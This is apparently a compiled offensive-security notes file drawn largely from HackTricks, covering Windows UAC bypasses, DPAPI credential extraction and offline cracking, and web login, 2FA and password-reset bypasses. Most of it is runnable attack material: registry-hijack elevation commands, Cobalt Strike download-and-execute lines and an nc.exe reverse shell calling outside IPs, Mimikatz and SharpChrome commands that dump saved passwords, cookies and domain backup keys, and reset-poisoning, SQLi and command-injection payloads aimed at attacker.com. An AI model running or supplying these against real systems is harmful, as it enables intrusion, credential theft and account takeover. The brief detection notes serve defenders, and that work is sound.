Some post-2024 chains no longer look like the classic `HKCU\Software\Classes` registry hijacks. For example, activation-context cache poisoning can chain a **drive remap** and **DLL redirection** to move from medium to high integrity through trusted UI / auto-elevated binaries such as `ctfmon.exe` and later targets like `fodhelper.exe`. Instead of duplicating the large PoC here, check the compact payload examples in:

> Source: HackTricks

---

## UAC Bypass with GUI

If you have access to a **GUI you can just accept the UAC prompt** when it appears; you do not really need a technical bypass. Therefore, obtaining a GUI session is often enough to bypass the practical friction added by UAC. Moreover, if you get a GUI session that someone was using (potentially via RDP) there are **some tools that will be running as administrator** from where you could **run** a **cmd** for example **as admin** directly without being prompted again by UAC like [**https://github.com/oski02/UAC-GUI-Bypass-appverif**](https://github.com/oski02/UAC-GUI-Bypass-appverif). This might be a bit more **stealthy**.

> Source: HackTricks

---

## UAC Bypass – fodhelper.exe (Registry hijack)

The trusted binary `fodhelper.exe` is auto-elevated on modern Windows. When launched, it queries the per-user registry path below without validating the `DelegateExecute` verb. Planting a command there allows a Medium Integrity process (user is in Administrators) to spawn a High Integrity process without a UAC prompt. Registry path queried by fodhelper: ```text HKCU\Software\Classes\ms-settings\Shell\Open\command ``` PowerShell steps (set your payload, then trigger) ```powershell # Optional: from a 32-bit shell on 64-bit Windows, spawn a 64-bit PowerShell for stability C:\\Windows\\sysnative\\WindowsPowerShell\\v1.0\\powershell -nop -w hidden -c "$PSVersionTable.PSEdition" # 1) Create the vulnerable key and values New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force | Out-Null New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force | Out-Null # 2) Set default command to your payload (example: reverse shell or cmd) # Replace <BASE64_PS> with your base64-encoded PowerShell (or any command) Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value …
```

> Source: HackTricks

---

## CurVer/extension hijack variant (HKCU only)

Recent samples abusing `fodhelper.exe` avoid `DelegateExecute` and instead **redirect the `ms-settings` ProgID** via the per-user `CurVer` value. The auto-elevated binary still resolves the handler under `HKCU`, so no admin token is needed to plant the keys:

```powershell
# Point ms-settings to a custom extension (.thm) and map that extension to our payload New-Item -Path "HKCU:\Software\Classes\.thm\Shell\Open" -Force | Out-Null New-ItemProperty -Path "HKCU:\Software\Classes\.thm\Shell\Open\command" -Name "(default)" -Value "C:\\ProgramData\\rKXujm.exe" -Force | Out-Null Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings" -Name "CurVer" -Value ".thm" -Force Start-Process "C:\\Windows\\System32\\fodhelper.exe" # auto-elevates and runs rKXujm.exe
```

Once elevated, malware commonly **disables future prompts** by setting `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` to `0`, then performs additional defense evasion (e.g., `Add-MpPreference -ExclusionPath C:\ProgramData`) and recreates persistence to run as high integrity. A typical persistence task stores an **XOR-encrypted PowerShell script** on disk and decodes/executes it …

> Source: HackTricks

---

## UAC bypass exploits

[**UACME**](https://github.com/hfiref0x/UACME) is a collection of UAC bypass techniques. Compile it with Visual Studio or MSBuild; the build creates several executables (for example, `Source\Akagi\output\x64\Debug\Akagi.exe`), so select the method appropriate to the target build.\ Be careful: some bypasses launch visible programs or prompts that can alert the user. UACME has the **build version from which each technique started working**. You can search for a technique affecting your versions:

```powershell
PS C:\> [environment]::OSVersion.Version Major Minor Build Revision ----- ----- ----- -------- 10 0 14393 0
```

Also, using [this](https://en.wikipedia.org/wiki/Windows_10_version_history) page you get the Windows release `1607` from the build versions. A practical workflow is to first **score the host build**, and only then fire the matching method:

```cmd
python main.py --scan uac Akagi64.exe 33 C:\Windows\System32\cmd.exe
```

- `WinPwnage` quickly compares the local build against its known UAC methods, which is useful to discard dead PoCs fast. - `UACME` remains the best public catalogue to map a bypass to a precise build. Version 3.7.1 added methods 83–85, while the …

> Source: HackTricks

---

## UAC bypass via `SilentCleanup` task (`HKCU\Environment\windir`)

`SilentCleanup` launches `cleanmgr.exe` with highest privileges and expands `%windir%` from the user environment. If you control `HKCU\Environment\windir`, you can redirect that expansion to an arbitrary command and get high integrity without a consent dialog. This method is still worth testing on recent builds because UACME keeps the technique active and recent issue tracking shows Windows 11 24H2 may only require small quoting adjustments.

```cmd
reg add "HKCU\Environment" /v windir /d "cmd.exe /c start powershell.exe" /f schtasks /Run /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup" reg delete "HKCU\Environment" /v windir /f
```

If the task quotes the path on that build, retry with the payload ending in a quote (for example `cmd.exe"`). Always clean up `HKCU\Environment\windir` after testing.

> Source: HackTricks

---

## More UAC bypass

Many classic UAC bypasses that abuse UI flows, COM objects, or desktop interaction require a **full interactive session** with the victim; a common `nc.exe` shell or a service running in **Session 0** is often not enough. You can often solve that using a **meterpreter** session. Migrate to a **process** that has the **Session** value equal to **1**: .png>) (_explorer.exe_ should works)

> Source: HackTricks

---

## UAC bypass via `SysWOW64\iscsicpl.exe` + user `PATH` DLL hijack

The 32-bit `C:\Windows\SysWOW64\iscsicpl.exe` is an **auto-elevated** binary that can be abused to load `iscsiexe.dll` by search order. If you can place a malicious `iscsiexe.dll` inside a **user-writable** folder and then modify the current user `PATH` (for example via `HKCU\Environment\Path`) so that folder is searched, Windows may load the attacker DLL inside the elevated `iscsicpl.exe` process **without showing a UAC prompt**. Practical notes: - This is useful when the current user is in **Administrators** but running at **Medium Integrity** due to UAC. - The **SysWOW64** copy is the relevant one for this bypass. Treat the **System32** copy as a separate binary and validate behavior independently. - The primitive is a combination of **auto-elevation** and **DLL search-order hijacking**, so the same ProcMon workflow used for other UAC bypasses is useful to validate the missing DLL load. Minimal flow:

```cmd
copy iscsiexe.dll %TEMP%\iscsiexe.dll reg add "HKCU\Environment" /v Path /t REG_SZ /d "%TEMP%" /f C:\Windows\System32\cmd.exe /c C:\Windows\SysWOW64\iscsicpl.exe
```

Detection ideas: - Alert on `reg add` / registry writes to `HKCU\Environment\Path` immediately followed by …

> Source: HackTricks

---

## UAC bypass with cobalt strike

The Cobalt Strike techniques will only work if UAC is not set at its max security level

```bash
# UAC bypass via token duplication elevate uac-token-duplication [listener_name] # UAC bypass via service elevate svc-exe [listener_name] # Bypass UAC with Token Duplication runasadmin uac-token-duplication powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))" # Bypass UAC with CMSTPLUA COM interface runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
```

**Empire** and **Metasploit** also have several modules to **bypass** the **UAC**.

> Source: HackTricks

---

## UAC disabled

If UAC is already disabled (`ConsentPromptBehaviorAdmin` is **`0`**) you can **execute a reverse shell with admin privileges** (high integrity level) using something like:

```bash
#Put your reverse shell instead of "calc.exe" Start-Process powershell -Verb runAs "calc.exe" Start-Process powershell -Verb runAs "C:\Windows\Temp\nc.exe -e powershell 10.10.14.7 4444"
```

> Source: HackTricks

---

## Access keys and data

- **Use SharpDPAPI** to get credentials from DPAPI encrypted files from the current session: ```bash # Decrypt user data ## Note that 'triage' is like running credentials, vaults, rdg and certificates SharpDPAPI.exe [credentials|vaults|rdg|keepass|certificates|triage] /unprotect # Decrypt machine data SharpDPAPI.exe machinetriage ``` - **Get credentials info** like the encrypted data and the guidMasterKey. ```bash mimikatz dpapi::cred /in:C:\Users\<username>\AppData\Local\Microsoft\Credentials\28350839752B38B238E5D56FDD7891A7 [...] guidMasterKey : {3e90dd9e-f901-40a1-b691-84d7f647b8fe} [...] pbData : b8f619[...snip...]b493fe [..] ``` - **Access masterkeys**: Decrypt a masterkey of a user requesting the **domain backup key** using RPC: ```bash # Mimikatz dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc # SharpDPAPI SharpDPAPI.exe masterkeys /rpc ``` The **SharpDPAPI** tool also supports these arguments for masterkey decryption (note how it's possible to use `/rpc` to get the domains backup key, `/password` to use a plaintext password, or `/pvk` to specify a DPAPI domain private key file...): ``` /target:FILE/folder - triage a specific masterkey, …
```

> Source: HackTricks

---

## Access other machine data

In **SharpDPAPI and SharpChrome** you can indicate the **`/server:HOST`** option to access a remote machine's data. Of course you need to be able to access that machine and in the following example it's supposed that the **domain backup encryption key is known**:

```bash
SharpDPAPI.exe triage /server:HOST /pvk:BASE64 SharpChrome cookies /server:HOST /pvk:BASE64
```

> Source: HackTricks

---

## Cracking masterkeys offline (Hashcat & DPAPISnoop)

Microsoft introduced a **context 3** masterkey format starting with Windows 10 v1607 (2016). `hashcat` v6.2.6 (December 2023) added hash-modes **22100** (DPAPI masterkey v1 context ), **22101** (context 1) and **22102** (context 3) allowing GPU-accelerated cracking of user passwords directly from the masterkey file. Attackers can therefore perform word-list or brute-force attacks without interacting with the target system. `DPAPISnoop` (2024) automates the process:

```bash
# Parse a whole Protect folder, generate hashcat format and crack DPAPISnoop.exe masterkey-parse C:\Users\bob\AppData\Roaming\Microsoft\Protect\<sid> --mode hashcat --outfile bob.hc hashcat -m 22102 bob.hc wordlist.txt -O -w4
```

The tool can also parse Credential and Vault blobs, decrypt them with cracked keys and export cleartext passwords.

> Source: HackTricks

---

## Find DPAPI Encrypted data

Common users **files protected** are in: - `C:\Users\username\AppData\Roaming\Microsoft\Protect\*` - `C:\Users\username\AppData\Roaming\Microsoft\Credentials\*` - `C:\Users\username\AppData\Roaming\Microsoft\Vault\*` - Check also changing `\Roaming\` to `\Local\` in the above paths. Enumeration examples:

```bash
dir /a:h C:\Users\username\AppData\Local\Microsoft\Credentials\ dir /a:h C:\Users\username\AppData\Roaming\Microsoft\Credentials\ Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\ Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

[**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI) can find DPAPI encrypted blobs in the file system, registry and B64 blobs:

```bash
# Search blobs in the registry search /type:registry [/path:HKLM] # Search complete registry by default # Search blobs in folders search /type:folder /path:C:\path\to\folder search /type:folder /path:C:\Users\username\AppData\ # Search a blob inside a file search /type:file /path:C:\path\to\file # Search a blob inside B64 encoded data search /type:base64 [/base:<base64 string>]
```

Note that [**SharpChrome**](https://github.com/GhostPack/SharpDPAPI) …

> Source: HackTricks

---

## Chromium/Edge/Electron quick recipes (SharpChrome)

- Current user, interactive decryption of saved logins/cookies (works even with Chrome 127+ app-bound cookies because the extra key is resolved from the user’s Credential Manager when running in user context):

```cmd
SharpChrome logins /browser:edge /unprotect SharpChrome cookies /browser:chrome /format:csv /unprotect
```

- Offline analysis when you only have files. First extract the AES state key from the profile’s "Local State" and then use it to decrypt the cookie DB:

```cmd
# Dump the AES state key from Local State (DPAPI will be used if running as the user) SharpChrome statekeys /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Local State" /unprotect # Copy the hex state key value (e.g., "48F5...AB") and pass it to cookies SharpChrome cookies /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Cookies" /statekey:48F5...AB /format:json
```

- Domain-wide/remote triage when you have the DPAPI domain backup key (PVK) and admin on the target host:

```cmd
SharpChrome cookies /server:HOST01 /browser:edge /pvk:BASE64 SharpChrome logins /server:HOST01 /browser:chrome /pvk:key.pvk
```

- If you have a user’s DPAPI prekey/credkey (from LSASS), you can skip …

> Source: HackTricks

---

## Handling Optional Entropy ("Third-party entropy")

Some applications pass an additional **entropy** value to `CryptProtectData`. Without this value the blob cannot be decrypted, even if the correct masterkey is known. Obtaining the entropy is therefore essential when targeting credentials protected in this way (e.g. Microsoft Outlook, some VPN clients). [**EntropyCapture**](https://github.com/SpecterOps/EntropyCapture) (2022) is a user-mode DLL that hooks the DPAPI functions inside the target process and transparently records any optional entropy that is supplied. Running EntropyCapture in **DLL-injection** mode against processes like `outlook.exe` or `vpnclient.exe` will output a file mapping each entropy buffer to the calling process and blob. The captured entropy can later be supplied to **SharpDPAPI** (`/entropy:`) or **Mimikatz** (`/entropy:<file>`) in order to decrypt the data.

```powershell
# Inject EntropyCapture into the current user's Outlook InjectDLL.exe -pid (Get-Process outlook).Id -dll EntropyCapture.dll # Later decrypt a credential blob that required entropy SharpDPAPI.exe blob /target:secret.cred /entropy:entropy.bin /ntlm:<hash>
```

> Source: HackTricks

---

## Offline decryption with Impacket dpapi.py

If you have the victim user’s SID and password (or NT hash), you can decrypt DPAPI masterkeys and Credential Manager blobs entirely offline using Impacket’s dpapi.py. - Identify artefacts on disk: - Credential Manager blob(s): %APPDATA%\Microsoft\Credentials\<hex> - Matching masterkey: %APPDATA%\Microsoft\Protect\<SID>\{GUID} - If file transfer tooling is flaky, base64 the files on-host and copy the output: ```powershell # Base64-encode files for copy/paste exfil [Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Credentials\C8D69E...B9")) [Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Protect\<SID>\556a2412-1275-4ccf-b721-e6a0b4f90407")) ``` - Decrypt the masterkey with the user’s SID and password/hash: ```bash # Plaintext password python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \ -sid S-1-5-21-1111-2222-3333-1107 -password 'UserPassword!' # Or with NT hash python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \ -sid S-1-5-21-1111-2222-3333-1107 -key 0x<NTLM_HEX> ``` - Use the decrypted masterkey to decrypt the credential blob: ```bash python3 dpapi.py credential -file …
```

> Source: HackTricks

---

## Common detections

- Access to files in `C:\Users\*\AppData\Roaming\Microsoft\Protect\*`, `C:\Users\*\AppData\Roaming\Microsoft\Credentials\*` and other DPAPI-related directories. - Especially from a network share like **C$** or **ADMIN$**. - Use of **Mimikatz**, **SharpDPAPI** or similar tooling to access LSASS memory or dump masterkeys. - Event **4662**: *An operation was performed on an object* – can be correlated with access to the **`BCKUPKEY`** object. - Event **4673/4674** when a process requests *SeTrustedCredManAccessPrivilege* (Credential Manager)

> Source: HackTricks

---

## 2023-2025 vulnerabilities & ecosystem changes

* **CVE-2023-36004 – Windows DPAPI Secure Channel Spoofing** (November 2023). An attacker with network access could trick a domain member into retrieving a malicious DPAPI backup key, allowing decryption of user masterkeys. Patched in November 2023 cumulative update – administrators should ensure DCs and workstations are fully patched. * **Chrome 127 “App-Bound” cookie encryption** (July 2024) replaced the legacy DPAPI-only protection with an additional key stored under the user’s **Credential Manager**. Offline decryption of cookies now requires both the DPAPI masterkey and the **GCM-wrapped app-bound key**. SharpChrome v2.3 and DonPAPI 2.x are able to recover the extra key when running with user context.

> Source: HackTricks

---

## List Vault

```bash
# From cmd vaultcmd /listcreds:"Windows Credentials" /all # From mimikatz mimikatz vault::list
```

> Source: HackTricks

---

## DPAPISnoop

[**DPAPISnoop**](https://github.com/Leftp/DPAPISnoop) is a C# parser for masterkey/credential/vault files that can output Hashcat/JtR formats and optionally invoke cracking automatically. It fully supports machine and user masterkey formats up to Windows 11 24H1.

> Source: HackTricks

---

## DonPAPI 2.x (2024-05)

[**DonPAPI**](https://github.com/login-securite/DonPAPI) can dump secrets protected by DPAPI automatically. The 2.x release introduced: * Parallel collection of blobs from hundreds of hosts * Parsing of **context 3** masterkeys and automatic Hashcat cracking integration * Support for Chrome "App-Bound" encrypted cookies (see next section) * A new **`--snapshot`** mode to repeatedly poll endpoints and diff newly-created blobs

> Source: HackTricks

---

## HEKATOMB

[**HEKATOMB**](https://github.com/Processus-Thief/HEKATOMB) is a tool that automates the extraction of all users and computers from the LDAP directory and the extraction of domain controller backup key through RPC. The script will then resolve all computers IP address and perform a smbclient on all computers to retrieve all DPAPI blobs of all users and decrypt everything with domain backup key. `python3 hekatomb.py -hashes :ed0052e5a66b1c8e942cc9481a50d56 DOMAIN.local/administrator@10.0.0.1 -debug -dnstcp` With extracted from LDAP computers list you can find every sub network even if you didn't know them !

> Source: HackTricks

---

## What is DPAPI

The Data Protection API (DPAPI) is primarily utilized within the Windows operating system for the **symmetric encryption of asymmetric private keys**, leveraging either user or system secrets as a significant source of entropy. This approach simplifies encryption for developers by enabling them to encrypt data using a key derived from the user's logon secrets or, for system encryption, the system's domain authentication secrets, thus obviating the need for developers to manage the protection of the encryption key themselves. The most common way to use DPAPI is through the **`CryptProtectData` and `CryptUnprotectData`** functions, which allow applications to encrypt and decrypt data using the security context of the currently logged-on process. By default, the data can be decrypted only by the same user or system context that encrypted it. These functions also accept an optional **entropy parameter** used during encryption and decryption. Data protected with optional entropy requires that same entropy value for decryption.

> Source: HackTricks

---

## Machine/System key generation

This is key used for the machine to encrypt data. It's based on the **DPAPI_SYSTEM LSA secret**, which is a special key that only the SYSTEM user can access. This key is used to encrypt data that needs to be accessible by the system itself, such as machine-level credentials or system-wide secrets. Note that these keys **don't have a domain backup** so they are only accesisble locally: - **Mimikatz** can access it dumping LSA secrets using the command: `mimikatz lsadump::secrets` - The secret is stored inside the registry, so an administrator could **modify the DACL permissions to access it**. The registry path is: `HKEY_LOCAL_MACHINE\SECURITY\Policy\Secrets\DPAPI_SYSTEM` - Offline extraction from registry hives is also possible. For example, as an administrator on the target, save the hives and exfiltrate them: ```cmd reg save HKLM\SYSTEM C:\Windows\Temp\system.hiv reg save HKLM\SECURITY C:\Windows\Temp\security.hiv ``` Then on your analysis box, recover the DPAPI_SYSTEM LSA secret from the hives and use it to decrypt machine-scope blobs (scheduled task passwords, service credentials, Wi‑Fi profiles, etc.): ```text mimikatz lsadump::secrets /system:C:\path\system.hiv …
```

> Source: HackTricks

---

## Master key extraction options

- If the user has domain admin privileges, they can access the **domain backup key** to decrypt all user master keys in the domain:

```bash
# Mimikatz lsadump::backupkeys /system:<DOMAIN CONTROLLER> /export # SharpDPAPI SharpDPAPI.exe backupkey [/server:SERVER.domain] [/file:key.pvk]
```

- With local admin privileges, it's possible to **access the LSASS memory** to extract the DPAPI master keys of all the connected users and the SYSTEM key.

```bash
# Mimikatz mimikatz sekurlsa::dpapi
```

- If the user has local admin privileges, they can access the **DPAPI_SYSTEM LSA secret** to decrypt the machine master keys:

```bash
# Mimikatz lsadump::secrets /system:DPAPI_SYSTEM /export
```

- If the password or hash NTLM of the user is known, you can **decrypt the master keys of the user directly**:

```bash
# Mimikatz dpapi::masterkey /in:<C:\PATH\MASTERKEY_LOCATON> /sid:<USER_SID> /password:<USER_PLAINTEXT> /protected # SharpDPAPI SharpDPAPI.exe masterkeys /password:PASSWORD
```

- If you are inside a session as the user, it's possible to ask the DC for the **backup key to decrypt the master keys using RPC**. If you are local admin and the user is logged in, you could **steal his session …

> Source: HackTricks

---

## Protected Data by DPAPI

Among the personal data protected by DPAPI are: - Windows creds - Internet Explorer and Google Chrome's passwords and auto-completion data - E-mail and internal FTP account passwords for applications like Outlook and Windows Mail - Passwords for shared folders, resources, wireless networks, and Windows Vault, including encryption keys - Passwords for remote desktop connections, .NET Passport, and private keys for various encryption and authentication purposes - Network passwords managed by Credential Manager and personal data in applications using CryptProtectData, such as Skype, MSN messenger, and more - Encrypted blobs inside the register - ... System protected data includes: - Wifi passwords - Scheduled task passwords - ...

> Source: HackTricks

---

## Users key generation

DPAPI derives a user-specific value (often called a **pre-key**) from the user's credentials. The exact derivation depends on the account and operating-system version. For example, Impacket tries an HMAC-SHA1 path based on the SHA-1 digest of the UTF-16LE password, another based on the password's MD4/NT hash, and a PBKDF2-SHA256-derived path for Protected Users. This is why offline tooling can often derive the required material from either the plaintext password or an available NT hash. This is specially interesting because if an attacker can obtain the user's password hash, they can: - **Decrypt any data that was encrypted using DPAPI** with that user's key without needing to contact any API - Try to **crack the password** offline trying to generate the valid DPAPI key DPAPI maintains one or more **master keys** for each user rather than creating a new master key for every protected blob. Each master key has a **GUID** (Globally Unique Identifier), and an encrypted blob records which master key protects it. Master keys are stored in the **`%APPDATA%\Microsoft\Protect\<sid>\<guid>`** directory, where `{SID}` is the user's Security Identifier. The master-key file contains material …

> Source: HackTricks

---

## Authentication and email verification bypass battery importe

OTP / LOGIN SHAPED FLOWS - Attacker account: submit OTP, COPY the request body, DROP the request; then create the account under victim email/phone reusing the attacker request body (state carryover). - Login-OTP response additions: add "type":3 to the response body; change "type":"login" to "register". Client-side artifacts need server continuation trust. - Cross-account OTP swap: two accounts request OTP; switch the codes both directions; check acceptance. - Trusted-device skip: body {"deviceAuth[remember]":true,"deviceAuth[answer]":"test"} -> DELETE the deviceAuth[answer] key so the saved-device path skips the secret question entirely. - Page harvesting: login vs registration vs password-reset page response diffs (user/pass discrepancy flaws); no account lockout; weak password policy (space-only password accepted); password not required for sensitive account updates.

---

## Authentication and email verification bypass battery importe

… ation vs password-reset page response diffs (user/pass discrepancy flaws); no account lockout; weak password policy (space-only password accepted); password not required for sensitive account updates. EMAIL-VERIFICATION CIRCULAR FAMILY (the core shapes) - A->B->A: account with victim@email -> change email to attacker -> click the verify link -> change email BACK to victim => shows verified with zero victim involvement. - No-click variant: victim@email, do NOT click; change to attacker@email; click; if victim@email is flagged verified => binding attached to the account, not the pending email. - A->B->C variant: change A->B (B gets link), then B->C (C gets link); click B's LINK -> if C verifies => latest-pending-email check missing (email in the mail is stale). - Race variant: Repeater queue - first request victim@email, second attacker@email, fire simultaneously; observe which lands verified. - Weak activation surfaces: unprotected activation URL /verify?user_id=1234; predictable token ?token=abcd1234; is_verified / 'is_varified' boolean tampering; direct /dashboard or /profile access pre-verification; HTTP-only (not HTTPS) verification links; activation link usable repeatedly => …

---

## Authentication and email verification bypass battery importe

… s; activation link usable repeatedly => repeated verified-area access. - Password reset requested, then email changed BEFORE clicking: link mails the ORIGINAL address => verification status unbinding. REGISTRATION EDGES - Whitespace-username collision: register the victim's username with whitespace padding (leading/trailing/inner) -> password-reset confusion resets the VICTIM password (validation strips whitespace; CTFd CVE-2020-7245 analog). - Append %20 to an existing email to bypass the 'email already exists' check; fake company-domain email to dodge registration verification. - Client response edits on registration failures (401->302, stripped fail messages) - server-truth required (see methodology trap note). - Cross-account session-expiry flaw: expired session prompts for a password; enter the OTHER account's password => returns INTO the first account (session/account binding flaw). - Unverified pre-registration of a real victim's email = pre-ATO family (see account-takeover note).

---

## Otp and 2fa bypass battery delta operational ladder imported

NOTE: HackTricks 2fa-bypass.md already covers the generic battery (brute, response manipulation, code reuse, no rate limit, direct next endpoint, forged Referer, OAuth path, session tricks). This note is the DELTA plus the operational ladder; validate everything live. Client-side-only tricks flagged - they are real bugs only when the SERVER trusts the client-modified state on a continuation request (see methodology trap note).

---

## Otp and 2fa bypass battery delta operational ladder imported

… onal ladder; validate everything live. Client-side-only tricks flagged - they are real bugs only when the SERVER trusts the client-modified state on a continuation request (see methodology trap note). REQUEST/RESPONSE TAMPERING - Remove 2FA/OTP parameter entirely, or remove code+param together; null/empty/000000 entry; boolean flips (otp_required:false, otpRequired false, remember flags); email-as-array in JSON. - OTP array membership bypass: send code as JSON array {"code":["1234","1111","REALCODE","2222",...]} or {"otp":[...]} - real where the backend flattens/membership-tests arrays instead of taking the single value. - /code-removal pattern (exam.me write-up): intercept the OTP-verify API request, delete the /code segment of the URL path, append password and password_confirmation fields in the body => new password set WITHOUT the OTP. - Response editing (CLIENT-SIDE ARTIFACT): 400->200, redirect Location edit, success:true injection, add "type":3, type login->register swap, strip failure messages. Requires server continuation-state trust to be a finding. - GET the next-step endpoint directly with forged Referer claiming the 2FA page; request method and Content-Type swaps.

---

## Otp and 2fa bypass battery delta operational ladder imported

… trip failure messages. Requires server continuation-state trust to be a finding. - GET the next-step endpoint directly with forged Referer claiming the 2FA page; request method and Content-Type swaps. OTP TOKEN LIFECYCLE - Old OTP still valid after use; code reusable (2FA code reusability); no expiry (test beyond 4-5 hours); verify endpoint no rate limit (bounded ffuf -X POST -fr "Provided token is invalid" per program policy); re-request flood on the email/SMS trigger side. - Cross-account swap: request OTP for accounts A and B; submit A's code on B (and inverse). Or: attacker completes the OTP flow, COPIES the request body, DROPS the request; then creates the account under victim email/phone reusing attacker's request body. - Same-session two-flow confusion: start the attacker-account flow and the victim-account flow in ONE browser session (same cookie jar); at the 2FA step complete the OWN flow, then access the NEXT step through the victim's pending flow in the same jar. - TOTP time-based attacks; OTP generator predictability; small bounded race bursts on the verify endpoint. - Version-dir hint: 2FA API under /v3/ style path => probe /v1/ and /v2/ older endpoints of the same …

---

## Otp and 2fa bypass battery delta operational ladder imported

… d attacks; OTP generator predictability; small bounded race bursts on the verify endpoint. - Version-dir hint: 2FA API under /v3/ style path => probe /v1/ and /v2/ older endpoints of the same feature. PRE-/POST-2FA SESSION LADDER - Pre-2FA cookie O2 (issued after password, before 2FA) vs post-2FA O3 comparison: if identical, submit a deliberately WRONG code and probe whether O2 alone already opens authenticated endpoints (account-update family) => 2FA enforced only as a UI gate. Details in dedicated note (pre-2FA vs post-2FA cookie comparison). - Pre-2FA session cookie leak variant: after password step (PHPSESSID-class cookie), refresh the 2FA page, capture the printed pre-login cookie, then reuse it in account-update requests => updates without completing 2FA. - Enable-plane: previously issued sessions stay valid after ENABLE-2FA (two browser surfaces).

---

## Otp and 2fa bypass battery delta operational ladder imported

… the printed pre-login cookie, then reuse it in account-update requests => updates without completing 2FA. - Enable-plane: previously issued sessions stay valid after ENABLE-2FA (two browser surfaces). FLOWS THAT SKIP 2FA - Password reset re-login asks no 2FA; 2FA auto-disabled after password reset; account activation/verification link logs in directly; unused signup verification link reused later as a login (each = bypass). - OAuth/OpenID misconfiguration login path (youst.in write-up). - Backup codes: enable endpoint accepts action backup_codes with victim email; brute/reuse/response-leak of codes; regenerated-per-call vs static; pair with CORS/XSS chains to pull codes from responses. - SIBLING SUBDOMAINS: 2FA bound on main domain may not bind on subdomain login/redirect: same creds login on embed.<target>.com-style subdomain then redirect to main => full access. Test subdomains explicitly. 2FA PAGE + ASSORTED - Info disclosure on the 2FA page itself (victim phone number / last digits) = separate reportable info-disclosure. - Pre-registration lockout: register victim's email before verification is required, self-enable 2FA (or enable-then-change-email if verification gates it) …

---

## Password reset battery poisoning hpp token lifecycle importe

HackTricks reset-password.md covers the generic page; this stores the full curated payload + lifecycle ladder. EMAIL-PARAMETER CONFUSION / HPP (apply to BOTH reset-link and OTP-email flows; try attacker-first AND victim-first orderings) - email=victim@gmail.com&email=attacker@gmail.com - email[]=victim@gmail.com&email[]=attacker@gmail.com - JSON array: {"email":["victim@gmail.com","attacker@gmail.com"]} - Duplicate JSON key: {"email":"victim@gmail.com","email":"attacker@gmail.com"} - Comma: email=victim@gmail.com,attacker@gmail.com ; comma-cc: victim@gmail.com,cc:attacker@gmail.com ; newline-cc: victim@gmail.com\ncc: attacker@gmail.com - Pipe: email=victim@gmail.com|attacker@gmail.com ; space: victim@gmail.com%20attacker@gmail.com - Header injection: %0aattacker@gmail.com ; %0d%0aattacker@gmail.com ; %0aBcc:attacker@gmail.com ; %0d%0aCc:attacker@gmail.com - JSON sibling keys: user.email:victim + email:attacker ; email-victim + email[0]:attacker ; email-victim + email.1:attacker ; trailing-space key "email " ; capital "Email" ; unicode escape …

---

## Password reset battery poisoning hpp token lifecycle importe

… u006dail ; backup_email:user ; nested user object. - GOAL: a token/OTP reaches the attacker inbox while the victim identity is referenced -> reset the victim (ATO) or verify attacker-controlled state. LINK / HOST POISONING - Host: attacker-collab ; X-Forwarded-Host: attacker-collab (and related headers until one works). - Dangling markup: Host: victim.com:'<a href=//attacker.com/? (dangling-markup reset-link capture). - Reset URL host manipulation shapes: POST https://attacker.com/resetpw.php ; POST @attacker.com/resetpw.php ; POST :@attacker.com/resetpw.php ; POST /resetpw.php@attacker.com. - Generate HTTP-only (not HTTPS) links; swap the embedded URL in the intercepted reset request body for a collaborator.

---

## Password reset battery poisoning hpp token lifecycle importe

/resetpw.php ; POST :@attacker.com/resetpw.php ; POST /resetpw.php@attacker.com. - Generate HTTP-only (not HTTPS) links; swap the embedded URL in the intercepted reset request body for a collaborator. TOKEN LIFECYCLE (h1 refs: 685007, 898841, 244642, 15166, 161924) - Token still valid AFTER USE; after a further reset request; after email change; after the password was changed in the active session; after logging back in with the ORIGINAL password. - IDOR on the reset endpoint (paramminer for hidden params; uid parameter learned from profile-update elsewhere). - Brute: ffuf -w tokens -u .../resetpw.php?token=FUZZ -fr "Provided token is invalid" (bounded, program-permitting). - Broken crypto / predictability of tokens; JWT misconfigurations on the flow. - LEAKAGE: token in the HTTP response body; in JS files; Referer-header leak by opening the reset page then clicking ANY outbound link incl. social share icons; token in the URL above; localStorage user_email edited then reload => link/email re-routed to attacker inbox.

---

## Password reset battery poisoning hpp token lifecycle importe

… r leak by opening the reset page then clicking ANY outbound link incl. social share icons; token in the URL above; localStorage user_email edited then reload => link/email re-routed to attacker inbox. INJECTION VIA THE EMAIL/USERNAME FIELD - SQLi: test@test.com'+(select*from(select(sleep(2)))a)+' ; SQLi in the CRLF variant /resetpassword?%0d%0aHost:%20attacker.com. - XSS / SSTI / HTMLi reflected in the email field or reset page; XXE if the forgot-password endpoint accepts XML; command injection: email=hello@$(whoami).collab-domain (backtick variant too). - Very long password => response stall or 5xx (application-level DoS, mostly P4). - Null bytes appended after the email; method and content-type swaps; missing rate limit on email triggering (email bombing). CROSS-FLOW ATO SHAPES - Reset-OTP intercept: change the email to the victim in the OTP submit request. - Reset-link URL swap: /forget-password/token?email=victim@gmail.com using the OWN account's token. - Whitespace-username confusion -> reset collision (see the authentication battery). - Race: request reset as attacker and victim simultaneously in Repeater -> SAME token in both inboxes -> reset the victim with it.

---

## Selfhosted recharge scas session customer portal api token e

